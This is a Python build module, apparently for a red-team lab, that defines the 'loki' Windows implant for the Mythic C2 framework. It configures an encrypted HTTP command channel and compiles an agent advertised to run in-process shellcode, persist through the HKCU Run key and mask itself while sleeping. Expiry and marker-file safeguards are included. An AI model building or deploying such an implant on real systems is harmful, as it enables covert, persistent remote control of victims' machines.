import asyncio
from datetime import datetime, timezone
import pathlib
import shutil
import tempfile
import uuid

from mythic_container.PayloadBuilder import *
from mythic_container.MythicCommandBase import *
from mythic_container.MythicRPC import *

from loki.build_config import (
    TRANSFER_ROOT,
    BuildConfigError,
    from_mythic,
    render_header,
)


class LokiAgent(PayloadType):
    name = "loki"
    file_extension = "exe"
    agent_type = AgentType.Agent
    author = "redteam-lab"
    supported_os = [SupportedOS.Windows]
    wrapper = False
    wrapped_payloads = []
    note = "Persistent x64 agent with native transfer, in-process shellcode, no-window exec, HKCU Run persistence, and Foliage-style masked sleep."
    supports_dynamic_loading = False
    supports_multiple_c2_in_build = False
    supports_multiple_c2_instances_in_build = False
    c2_profiles = ["http"]
    mythic_encrypts = True
    translation_container = "loki_translator"
    message_uuid_length = 16
    semver = "0.3.0"
    build_parameters = [
        BuildParameter(
            name="transfer_root",
            parameter_type=BuildParameterType.String,
            description=(
                "Absolute local Windows directory used by download, upload, and "
                "the JSONL audit. Default: C:\\ProgramData\\Loki\\Transfer"
            ),
            required=True,
            default_value=TRANSFER_ROOT,
        )
    ]

    c2_parameter_deviations = {
        "http": {
            "AESPSK": C2ParameterDeviation(
                supported=True,
                choices=["aes256_hmac"],
                default_value="aes256_hmac",
            ),
            "headers": C2ParameterDeviation(
                supported=True,
                dictionary_choices=[
                    DictionaryChoice(
                        name="User-Agent",
                        default_value="Loki/0.2/0.2",
                        default_show=True,
                    )
                ],
            ),
            "get_uri": C2ParameterDeviation(supported=False),
            "query_path_name": C2ParameterDeviation(supported=False),
            "killdate": C2ParameterDeviation(supported=False),
            "encrypted_exchange_check": C2ParameterDeviation(supported=False),
            "callback_jitter": C2ParameterDeviation(supported=True),
            "callback_interval": C2ParameterDeviation(supported=True),
            "proxy_host": C2ParameterDeviation(supported=False),
            "proxy_port": C2ParameterDeviation(supported=False),
            "proxy_user": C2ParameterDeviation(supported=False),
            "proxy_pass": C2ParameterDeviation(supported=False),
        }
    }

    agent_path = pathlib.Path(".") / "loki"
    agent_code_path = agent_path / "agent_code"
    build_steps = [
        BuildStep(
            step_name="Validating",
            step_description="Validating bounded C2 and safety configuration",
        ),
        BuildStep(
            step_name="Compiling",
            step_description="Cross-compiling the x64 console executable with MinGW",
        ),
    ]

    async def _step(self, name: str, success: bool, stdout: str = "", stderr: str = ""):
        await SendMythicRPCPayloadUpdatebuildStep(
            MythicRPCPayloadUpdateBuildStepMessage(
                PayloadUUID=self.uuid,
                StepName=name,
                StepStdout=stdout,
                StepStderr=stderr,
                StepSuccess=success,
            )
        )

    async def build(self) -> BuildResponse:
        response = BuildResponse(status=BuildStatus.Error)
        try:
            if len(self.c2info) != 1:
                raise BuildConfigError("Loki requires exactly one HTTP C2 profile")
            c2 = self.c2info[0]
            profile = c2.get_c2profile()
            if profile.get("name") != "http":
                raise BuildConfigError("Loki supports only the official http C2 profile")

            build_id = str(uuid.uuid4())
            built_unix = int(datetime.now(timezone.utc).timestamp())
            config = from_mythic(
                payload_uuid=self.uuid,
                c2_parameters=c2.get_parameters_dict(),
                build_id=build_id,
                built_unix=built_unix,
                transfer_root=self.get_parameter("transfer_root") or TRANSFER_ROOT,
            )
            await self._step(
                "Validating",
                True,
                stdout=(
                    f"Build ID: {build_id}\n"
                    f"Expires UTC: {datetime.fromtimestamp(config.expires_unix, timezone.utc).isoformat()}\n"
                    "C2: one HTTP profile, AES256-HMAC, no proxy\n"
                ),
            )

            with tempfile.TemporaryDirectory(prefix="loki-build-") as temporary:
                temporary_path = pathlib.Path(temporary)
                source_path = temporary_path / "agent"
                build_path = temporary_path / "build"
                generated_path = build_path / "generated"
                shutil.copytree(self.agent_code_path, source_path)
                generated_path.mkdir(parents=True)
                (generated_path / "loki_config.h").write_text(
                    render_header(config), encoding="utf-8", newline="\n"
                )

                process = await asyncio.create_subprocess_exec(
                    "make",
                    "-C",
                    str(source_path),
                    f"BUILD_DIR={build_path}",
                    f"CONFIG_DIR={generated_path}",
                    "all",
                    stdout=asyncio.subprocess.PIPE,
                    stderr=asyncio.subprocess.PIPE,
                )
                stdout_data, stderr_data = await process.communicate()
                stdout = stdout_data.decode("utf-8", errors="replace")
                stderr = stderr_data.decode("utf-8", errors="replace")
                if process.returncode != 0:
                    await self._step("Compiling", False, stdout=stdout, stderr=stderr)
                    response.build_stdout = stdout
                    response.build_stderr = stderr
                    return response

                artifact = build_path / "loki.exe"
                response.payload = artifact.read_bytes()
                response.updated_filename = "loki.exe"
                response.build_stdout = stdout
                response.build_stderr = stderr
                response.build_message = (
                    "Loki 0.3.0 built for Windows x64.\n"
                    f"Build ID: {build_id}\n"
                    f"Marker path: {config.marker_path}\n"
                    f"Marker content: {config.marker_token.rstrip()}\n"
                    f"Transfer root: {config.transfer_root}\n"
                    f"Transfer chunk: {config.transfer_chunk_size} bytes, no fixed file ceiling\n"
                    f"Sleep: {config.sleep_seconds}s with {config.jitter_percent}% jitter\n"
                    f"Expires UTC: {datetime.fromtimestamp(config.expires_unix, timezone.utc).isoformat()}\n"
                    "Create the marker and transfer directory only on the authorized test VM."
                )
                response.set_status(BuildStatus.Success)
                await self._step("Compiling", True, stdout=stdout, stderr=stderr)
                return response
        except (BuildConfigError, OSError, ValueError) as exc:
            response.build_stderr = str(exc)
            await self._step("Validating", False, stderr=str(exc))
            return response
